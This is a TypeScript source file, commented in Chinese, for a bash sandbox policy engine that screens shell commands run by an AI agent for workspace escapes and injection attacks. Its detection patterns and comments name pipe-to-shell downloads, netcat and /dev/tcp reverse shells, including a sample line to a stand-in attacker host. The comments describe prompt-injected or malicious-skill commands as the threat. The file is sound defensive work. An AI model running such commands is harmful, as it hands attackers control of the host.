/**
 * EFY Bash Sandbox Policy Engine
 * v0.2 M12 PR4 修订 · workspace 边界优先 · L1 仅留代码注入防御
 *
 * 设计原则(用户拍板 2026-05-20):
 * - workspace 内自由(rm -rf node_modules / chmod / chown 等用户文件操作)
 * - 跨 workspace 越界硬拦(L2 · 嵌套 shell + env 展开)
 * - LLM/skill 注入逃逸防御(L1 仅留:pipe-to-shell / nc -e / /dev/tcp 反弹)
 * - admin disabled=true 整体关沙箱(高 AuditLog · 红线 44 修订)
 *
 * 已删 L1 规则(用户在 workspace 内应自由):
 * - rm -r/-R 通用拦截(workspace 内自由删 · L2 拦绝对路径越界)
 * - sudo* / mkfs / dd /dev/ / shutdown / reboot / init 0|6(unprivileged 跑不起 · 拦无意义)
 * - chmod 777 / chown 777(改自己文件权限自由)
 *
 * 红线 44 修订 · L1 默认永远生效 · admin disabled=true 例外
 * 红线 45 · checkCommand 同步 < 5ms · 不做网络 / 异步调用
 */

import { homedir } from 'node:os';
import { resolve, isAbsolute } from 'node:path';
import { parse as shellParse } from 'shell-quote';

export interface BashPolicyConfig {
  allowedPaths?: string[];
  customBlockPatterns?: string[];
  networkAuditEnabled?: boolean;
  /**
   * v0.2 M14 PR-A 修订 · 只读路径白名单(member/viewer 视角看 _shared/)。
   * 路径落在此 + 命令非纯只读(ls/cat/grep/find/head/tail/less/file/stat/wc/sort/uniq/diff)
   * → block · admin 时该列表空(admin 可写所有共享)。
   */
  readonlyPaths?: string[];
  /**
   * v0.2 M12 PR4 修订 · admin 显式整体关沙箱(全 layer skip · 红线 44 例外)。
   * 启用时调用方(conversations.service spawn 路径)负责落 AuditLog
   * `extension.bash_guard.disabled_session_start` 高显著标记。
   */
  disabled?: boolean;
}

export interface Verdict {
  action: 'allow' | 'block' | 'audit';
  reason: string;
  layer?: 1 | 2 | 3 | 4;
}

/**
 * Layer 1 · 代码注入 / 反弹 shell · workspace 边界正交的攻击
 * 这些命令"无路径但破坏边界" · L2 拦不住:
 *   - LLM prompt injection 诱导 → curl|sh 远程拉脚本立即执行
 *   - 恶意 skill → nc -e attacker.com 反弹 shell · attacker 拿到当前进程 shell
 */
const LAYER1_PATTERNS: ReadonlyArray<{ pattern: RegExp; reason: string }> = [
  // 网络下载管道到 shell:curl/wget/fetch · attacker 控制的代码立即执行
  {
    pattern: /\b(curl|wget|fetch)\b[^|]*\|\s*(sh|bash|zsh|fish|tcsh|csh|ksh|dash)\b/i,
    reason: 'pipe network content to shell',
  },
  // 编码/脚本解释器管道到 shell · 常见 curl|sh 绕过手法
  {
    pattern: /\b(base64|xxd|openssl|python\d?|perl|ruby|node|php|awk|sed)\b[^|]*\|\s*(sh|bash|zsh|fish|tcsh|csh|ksh|dash)\b/i,
    reason: 'pipe decoded/interpreted content to shell',
  },
  // netcat reverse shell · attacker 拿到当前进程 shell
  { pattern: /\bnc\b[^|;&]*\s+-[a-z]*e[a-z]*\b/i, reason: 'netcat reverse shell' },
  // /dev/tcp 反弹 shell · bash -i >& /dev/tcp/attacker/4444
  { pattern: /\/dev\/tcp\//i, reason: 'bash reverse shell via /dev/tcp' },
];

const NETWORK_AUDIT_PATTERN =
  /\b(curl|wget|fetch|nc|netcat|ssh|scp|rsync|nslookup|dig|telnet|ftp|sftp)\b\s+\S/i;

/** 嵌套 shell wrapper · 需要递归 parse 内嵌命令的路径越界 */
const SHELL_INTERPRETERS = new Set(['bash', 'sh', 'zsh', 'fish', 'tcsh', 'csh', 'ksh', 'dash']);

/**
 * v0.2 M14 PR-A · 只读命令白名单(member/viewer 视角下 · 落 readonlyPaths 路径的命令必须 ⊆ 此集合)。
 * 其他命令(rm/mv/cp/touch/sed -i/dd/echo>/redirection 等)对 readonlyPaths 视为写 → block。
 */
const READONLY_COMMANDS = new Set([
  'ls', 'cat', 'grep', 'find', 'head', 'tail', 'less', 'more', 'file', 'stat',
  'wc', 'sort', 'uniq', 'diff', 'cmp', 'md5sum', 'sha256sum', 'shasum',
  'cut', 'awk', 'tr', 'rev', 'tac', 'nl', 'fold', 'expand', 'pr',
  'tree', 'du', 'echo', 'printf', 'true', 'false', 'realpath', 'basename', 'dirname',
]);

const NESTED_PARSE_MAX_DEPTH = 3;

function safeShellParse(cmd: string): unknown[] {
  try {
    // 传 process.env · 让 shell-quote 展开 $HOME / $USER / $VAR · L2 能 detect env-based 越界
    return shellParse(cmd, process.env as Record<string, string>) as unknown[];
  } catch {
    return [];
  }
}

function expandHome(token: string): string {
  if (token === '~') return homedir();
  if (token.startsWith('~/')) return resolve(homedir(), token.slice(2));
  return token;
}

function isPathLike(token: string): boolean {
  return token.startsWith('/') || token.startsWith('~');
}

/**
 * v0.2 M14 PR-A · 检查命令含相对路径形式的 readonly 文件夹引用(例如 `_shared/x`)。
 * Pi 不解 symlink · `_shared` 是 workspace 根的软链 · 直接看命令文本是否含 `_shared/` 或 `_collab/`(仅 _shared 需 block)。
 * 比 path 解析更简单粗暴 · 但精确(只有这两个共享别名 · 不会误伤)。
 */
function commandReferencesReadonlyAlias(command: string, readonlyPaths: string[]): boolean {
  if (readonlyPaths.length === 0) return false;
  // workspace 根挂载的 _shared 软链(member 视角)· 任何形式的 `_shared` 引用
  // 包括 `_shared/x`、`./_shared/x`、`_shared/*` glob 等
  return /(?:^|[\s/'"=])_shared(?:\/|\s|$|['"])/.test(command);
}

interface PathCheck {
  allowed: boolean;
  /** resolve 后绝对路径(env / ~ / .. 已展开)· 审计 reason 用 · 不暴露 token 原文 */
  normalized: string;
}

function checkPathAllowed(token: string, roots: string[]): PathCheck {
  const target = expandHome(token);
  const normalized = isAbsolute(target) ? resolve(target) : target;
  if (!isAbsolute(target)) return { allowed: true, normalized };
  if (roots.length === 0) {
    // allowedPaths 缺失时绝对路径默认拒绝 · 防 admin 误清配置后越界
    return { allowed: false, normalized };
  }
  const allowed = roots.some((root) => {
    const rNorm = resolve(root);
    return normalized === rNorm || normalized.startsWith(rNorm + '/');
  });
  return { allowed, normalized };
}

/**
 * 递归扫描所有路径 token · 处理 `bash -c "..."` / `sh -c "..."` 等嵌套 shell
 * 深度上限 3 防 fork 炸。
 */
function collectAllPathLikeTokens(command: string, depth = 0): string[] {
  if (depth > NESTED_PARSE_MAX_DEPTH) return [];
  const tokens = safeShellParse(command);
  const paths: string[] = [];
  for (let i = 0; i < tokens.length; i++) {
    const t = tokens[i];
    if (typeof t !== 'string') continue;
    if (isPathLike(t)) paths.push(t);
    // 嵌套 shell:`bash -c <inner>` · `sh -c <inner>`
    if (SHELL_INTERPRETERS.has(t)) {
      for (let j = i + 1; j < tokens.length; j++) {
        if (tokens[j] === '-c' && j + 1 < tokens.length && typeof tokens[j + 1] === 'string') {
          paths.push(...collectAllPathLikeTokens(tokens[j + 1] as string, depth + 1));
          break;
        }
      }
    }
  }
  return paths;
}

/**
 * v0.2 M14 PR-A · 检查命令是否写入只读路径(non-admin 视角下 _shared/)。
 * - 任一 path token 落 readonlyPaths · 但命令头不在 READONLY_COMMANDS → block
 * - 嵌套 shell:递归 parse 内嵌命令头是否只读
 * - redirection >/>> 落 readonlyPaths → block(shellParse 给出 '>' token 后跟 path)
 */
function checkReadonlyViolation(
  command: string,
  pathTokens: string[],
  readonlyPaths: string[],
  depth = 0,
): Verdict | null {
  if (depth > NESTED_PARSE_MAX_DEPTH) return null;

  // 绝对路径 token 落 readonlyPaths · 或命令文本含 `_shared/`(workspace 软链相对形式)
  const absHits = pathTokens
    .map((t) => ({ token: t, ...checkPathAllowed(t, readonlyPaths) }))
    .filter((p) => p.allowed);
  const aliasHit = commandReferencesReadonlyAlias(command, readonlyPaths);
  if (absHits.length === 0 && !aliasHit) return null;
  const hitNormalized = absHits[0]?.normalized ?? '_shared/';

  // 命令头(可能是嵌套 shell · 递归找内层命令头)
  const tokens = safeShellParse(command);
  if (tokens.length === 0) return null;
  const head = typeof tokens[0] === 'string' ? (tokens[0] as string) : '';

  // redirection 写入:shellParse 给出 { op: '>' } 或 { op: '>>' } token
  for (const t of tokens) {
    if (typeof t === 'object' && t !== null && 'op' in t) {
      const op = (t as { op: string }).op;
      if (op === '>' || op === '>>') {
        return {
          action: 'block',
          reason: `write redirection to readonly path: ${hitNormalized}`,
          layer: 2,
        };
      }
    }
  }

  // 嵌套 shell:递归
  if (SHELL_INTERPRETERS.has(head)) {
    for (let j = 1; j < tokens.length; j++) {
      if (tokens[j] === '-c' && j + 1 < tokens.length && typeof tokens[j + 1] === 'string') {
        const inner = tokens[j + 1] as string;
        const innerPathTokens = collectAllPathLikeTokens(inner, depth + 1);
        const v = checkReadonlyViolation(inner, innerPathTokens, readonlyPaths, depth + 1);
        if (v) return v;
        break;
      }
    }
    return null;
  }

  // 命令头不在只读白名单 → block
  if (!READONLY_COMMANDS.has(head)) {
    return {
      action: 'block',
      reason: `command "${head}" writes to readonly path: ${hitNormalized}`,
      layer: 2,
    };
  }
  return null;
}

export function checkCommand(command: string, config: BashPolicyConfig): Verdict {
  // admin disabled · 全 layer 短路(红线 44 修订 · 调用方负责落 AuditLog)
  if (config.disabled === true) {
    return { action: 'allow', reason: 'sandbox disabled by admin' };
  }

  // Layer 1 · 代码注入 / 反弹 shell
  for (const { pattern, reason } of LAYER1_PATTERNS) {
    if (pattern.test(command)) return { action: 'block', reason, layer: 1 };
  }

  // Layer 2 · 路径越界 · 递归 + env 展开
  const allowedPaths = config.allowedPaths ?? [];
  const pathTokens = collectAllPathLikeTokens(command);
  for (const token of pathTokens) {
    const check = checkPathAllowed(token, allowedPaths);
    if (!check.allowed) {
      return { action: 'block', reason: `path outside allowed: ${check.normalized}`, layer: 2 };
    }
  }

  // Layer 2.5 · 只读路径写入防御(v0.2 M14 PR-A · _shared/ member 防越权)
  //  · readonlyPaths 任一前缀命中且命令头不在 READONLY_COMMANDS · block
  //  · admin 时 readonlyPaths 为空 · 跳过
  const readonlyPaths = config.readonlyPaths ?? [];
  if (readonlyPaths.length > 0) {
    const verdict = checkReadonlyViolation(command, pathTokens, readonlyPaths);
    if (verdict) return verdict;
  }

  // Layer 3 · admin 自定义 regex
  for (const userPattern of config.customBlockPatterns ?? []) {
    try {
      if (new RegExp(userPattern, 'i').test(command)) {
        return { action: 'block', reason: `custom rule: ${userPattern}`, layer: 3 };
      }
    } catch {
      /* 无效 regex 在 admin save 时校验 · 这里宽容跳过 */
    }
  }

  // Layer 4 · 网络外联 audit(不 block)
  if ((config.networkAuditEnabled ?? true) && NETWORK_AUDIT_PATTERN.test(command)) {
    return { action: 'audit', reason: 'network outbound', layer: 4 };
  }

  return { action: 'allow', reason: '' };
}
